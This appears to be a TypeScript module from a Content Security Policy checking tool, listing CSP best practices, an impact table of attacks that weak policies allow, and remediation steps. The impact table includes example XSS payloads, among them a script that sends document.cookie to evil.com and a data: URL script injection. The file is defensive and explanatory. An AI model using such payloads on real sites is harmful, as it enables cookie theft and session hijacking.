import { RiskLevel } from "./types";

export interface BestPractice {
  id: string;
  title: string;
  description: string;
  directive: string;
  recommendedValue: string;
  risk: RiskLevel;
  references: string[];
}

export const BEST_PRACTICES: BestPractice[] = [
  {
    id: "use-default-src",
    title: "Define a default-src directive",
    description:
      "The default-src directive serves as a fallback for other fetch directives. Without it, undefined resource types may load from any source.",
    directive: "default-src",
    recommendedValue: "'self'",
    risk: "high",
    references: [
      "https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/default-src",
    ],
  },
  {
    id: "block-object-src",
    title: "Block plugin content with object-src",
    description:
      "Plugins like Flash and Java can bypass CSP restrictions. Blocking them prevents potential security vulnerabilities.",
    directive: "object-src",
    recommendedValue: "'none'",
    risk: "medium",
    references: [
      "https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/object-src",
    ],
  },
  {
    id: "restrict-base-uri",
    title: "Restrict base-uri",
    description:
      "Without base-uri restrictions, attackers can inject a <base> tag to change the base URL for all relative URLs, potentially hijacking script loads.",
    directive: "base-uri",
    recommendedValue: "'self' or 'none'",
    risk: "medium",
    references: [
      "https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/base-uri",
    ],
  },
  {
    id: "prevent-clickjacking",
    title: "Prevent clickjacking with frame-ancestors",
    description:
      "The frame-ancestors directive specifies which sources can embed the page in frames. This prevents clickjacking attacks.",
    directive: "frame-ancestors",
    recommendedValue: "'self' or 'none'",
    risk: "medium",
    references: [
      "https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/frame-ancestors",
    ],
  },
  {
    id: "restrict-form-action",
    title: "Restrict form submissions",
    description:
      "The form-action directive limits where forms can submit data, preventing form hijacking attacks.",
    directive: "form-action",
    recommendedValue: "'self'",
    risk: "low",
    references: [
      "https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/form-action",
    ],
  },
  {
    id: "avoid-unsafe-inline",
    title: "Avoid unsafe-inline for scripts",
    description:
      "The 'unsafe-inline' keyword allows inline scripts, which defeats the primary purpose of CSP (preventing XSS). Use nonces or hashes instead.",
    directive: "script-src",
    recommendedValue: "'nonce-<random>' or 'sha256-<hash>'",
    risk: "critical",
    references: [
      "https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/script-src",
      "https://web.dev/strict-csp/",
    ],
  },
  {
    id: "avoid-unsafe-eval",
    title: "Avoid unsafe-eval",
    description:
      "The 'unsafe-eval' keyword allows eval() and similar APIs that can execute arbitrary strings as code. This is a major security risk.",
    directive: "script-src",
    recommendedValue: "Remove 'unsafe-eval' and refactor code",
    risk: "critical",
    references: [
      "https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/script-src",
    ],
  },
  {
    id: "use-strict-dynamic",
    title: "Consider strict-dynamic for modern apps",
    description:
      "The 'strict-dynamic' keyword allows scripts loaded by trusted scripts to execute. Combined with nonces, this simplifies CSP for modern JavaScript apps.",
    directive: "script-src",
    recommendedValue: "'strict-dynamic' 'nonce-<random>'",
    risk: "info",
    references: [
      "https://web.dev/strict-csp/",
      "https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/script-src#strict-dynamic",
    ],
  },
  {
    id: "upgrade-insecure",
    title: "Upgrade insecure requests",
    description:
      "The upgrade-insecure-requests directive automatically upgrades HTTP requests to HTTPS, helping migrate to HTTPS.",
    directive: "upgrade-insecure-requests",
    recommendedValue: "(boolean directive)",
    risk: "low",
    references: [
      "https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/upgrade-insecure-requests",
    ],
  },
  {
    id: "use-report-uri",
    title: "Enable CSP violation reporting",
    description:
      "Use report-uri or report-to to receive reports when CSP blocks content. This helps identify issues and potential attacks.",
    directive: "report-to",
    recommendedValue: "report-to <group-name>",
    risk: "info",
    references: [
      "https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/report-to",
    ],
  },
];

export interface ImpactInfo {
  pattern: string;
  attacks: string[];
  severity: string;
  realWorldExample: string;
}

export const IMPACT_DATABASE: Record<string, ImpactInfo> = {
  "unsafe-inline-script": {
    pattern: "'unsafe-inline' in script-src",
    attacks: [
      "Cross-Site Scripting (XSS)",
      "Inline script injection",
      "Event handler injection",
    ],
    severity: "Allows attackers to execute arbitrary JavaScript if they can inject HTML",
    realWorldExample:
      "Attacker injects <script>document.location='https://evil.com/steal?cookie='+document.cookie</script> to steal cookies",
  },
  "unsafe-eval": {
    pattern: "'unsafe-eval' in script-src",
    attacks: [
      "Code injection via eval()",
      "DOM-based XSS",
      "Prototype pollution exploitation",
    ],
    severity: "Allows execution of dynamically constructed code strings",
    realWorldExample:
      "Attacker exploits eval(userInput) to execute: eval('alert(document.cookie)')",
  },
  wildcard: {
    pattern: "* (wildcard) source",
    attacks: [
      "Loading malicious scripts from any domain",
      "Data exfiltration",
      "Cryptojacking",
    ],
    severity: "Completely defeats the purpose of CSP",
    realWorldExample:
      "Attacker loads malicious script from attacker-controlled domain that bypasses all restrictions",
  },
  "data-uri-script": {
    pattern: "data: in script-src",
    attacks: [
      "XSS via data: URLs",
      "Inline script execution",
    ],
    severity: "Allows executing scripts embedded in data: URLs",
    realWorldExample:
      "Attacker injects <script src='data:text/javascript,alert(1)'></script>",
  },
  "missing-frame-ancestors": {
    pattern: "Missing frame-ancestors",
    attacks: [
      "Clickjacking",
      "UI redressing",
      "Frame-based phishing",
    ],
    severity: "Page can be embedded in malicious iframes",
    realWorldExample:
      "Attacker embeds your login page in transparent iframe, user clicks 'like' but actually clicks 'transfer money'",
  },
  "http-source": {
    pattern: "HTTP (non-HTTPS) sources",
    attacks: [
      "Man-in-the-Middle (MITM)",
      "Content injection",
      "Session hijacking",
    ],
    severity: "Resources can be tampered with during transmission",
    realWorldExample:
      "Attacker on same WiFi intercepts HTTP script request and injects malicious code",
  },
  "missing-object-src": {
    pattern: "Missing object-src",
    attacks: [
      "Flash-based XSS",
      "Plugin exploits",
      "Legacy plugin attacks",
    ],
    severity: "Plugins can bypass CSP restrictions",
    realWorldExample:
      "Attacker embeds malicious Flash file that executes JavaScript in page context",
  },
};

export function getImpactForIssue(issue: string): ImpactInfo | null {
  if (issue.includes("unsafe-inline") && issue.toLowerCase().includes("script")) {
    return IMPACT_DATABASE["unsafe-inline-script"];
  }
  if (issue.includes("unsafe-eval")) {
    return IMPACT_DATABASE["unsafe-eval"];
  }
  if (issue.includes("wildcard") || issue === "Uses wildcard (*) source") {
    return IMPACT_DATABASE["wildcard"];
  }
  if (issue.includes("data:") && issue.toLowerCase().includes("script")) {
    return IMPACT_DATABASE["data-uri-script"];
  }
  if (issue.includes("frame-ancestors")) {
    return IMPACT_DATABASE["missing-frame-ancestors"];
  }
  if (issue.includes("HTTP") || issue.includes("non-HTTPS")) {
    return IMPACT_DATABASE["http-source"];
  }
  if (issue.includes("object-src")) {
    return IMPACT_DATABASE["missing-object-src"];
  }
  return null;
}

export interface ImprovementStep {
  step: number;
  action: string;
  code?: string;
}

export function getImprovementSteps(directive: string, issue: string): ImprovementStep[] {
  // unsafe-inline in scripts
  if (issue.includes("unsafe-inline") && directive.includes("script")) {
    return [
      {
        step: 1,
        action: "Generate a random nonce for each request on your server",
        code: "const nonce = crypto.randomBytes(16).toString('base64');",
      },
      {
        step: 2,
        action: "Add the nonce to your CSP header",
        code: `script-src 'nonce-\${nonce}' 'strict-dynamic';`,
      },
      {
        step: 3,
        action: "Add the nonce attribute to all inline scripts",
        code: `<script nonce="\${nonce}">...</script>`,
      },
      {
        step: 4,
        action: "Remove 'unsafe-inline' from script-src",
      },
    ];
  }

  // unsafe-eval
  if (issue.includes("unsafe-eval")) {
    return [
      {
        step: 1,
        action: "Identify code using eval(), Function(), setTimeout(string), setInterval(string)",
      },
      {
        step: 2,
        action: "Replace eval() with safer alternatives like JSON.parse() for JSON data",
        code: "// Instead of: eval('(' + jsonString + ')')\nJSON.parse(jsonString);",
      },
      {
        step: 3,
        action: "Replace Function() constructor with regular functions",
      },
      {
        step: 4,
        action: "Use function references instead of strings in setTimeout/setInterval",
        code: "// Instead of: setTimeout('doSomething()', 1000)\nsetTimeout(doSomething, 1000);",
      },
    ];
  }

  // Missing object-src
  if (issue.includes("object-src")) {
    return [
      {
        step: 1,
        action: "Add object-src 'none' to your CSP",
        code: "object-src 'none';",
      },
      {
        step: 2,
        action: "If you need plugins, specify exact sources instead of allowing all",
      },
    ];
  }

  // Missing base-uri
  if (issue.includes("base-uri")) {
    return [
      {
        step: 1,
        action: "Add base-uri directive to your CSP",
        code: "base-uri 'self';",
      },
      {
        step: 2,
        action: "If you don't use <base> tags, use 'none' instead",
        code: "base-uri 'none';",
      },
    ];
  }

  // Missing frame-ancestors
  if (issue.includes("frame-ancestors")) {
    return [
      {
        step: 1,
        action: "Add frame-ancestors directive to prevent clickjacking",
        code: "frame-ancestors 'self';",
      },
      {
        step: 2,
        action: "Use 'none' if the page should never be embedded",
        code: "frame-ancestors 'none';",
      },
    ];
  }

  // Wildcard
  if (issue.includes("wildcard")) {
    return [
      {
        step: 1,
        action: "Identify all legitimate sources for this resource type",
      },
      {
        step: 2,
        action: "Replace * with specific domain allowlist",
        code: `${directive} 'self' https://trusted-cdn.com https://api.example.com;`,
      },
    ];
  }

  // HTTP sources
  if (issue.includes("HTTP") || issue.includes("non-HTTPS")) {
    return [
      {
        step: 1,
        action: "Change all http:// sources to https://",
      },
      {
        step: 2,
        action: "Add upgrade-insecure-requests directive",
        code: "upgrade-insecure-requests;",
      },
      {
        step: 3,
        action: "Ensure all resources are available over HTTPS",
      },
    ];
  }

  // Generic improvement
  return [
    {
      step: 1,
      action: `Review the ${directive} directive configuration`,
    },
    {
      step: 2,
      action: "Apply the principle of least privilege - only allow what's needed",
    },
  ];
}
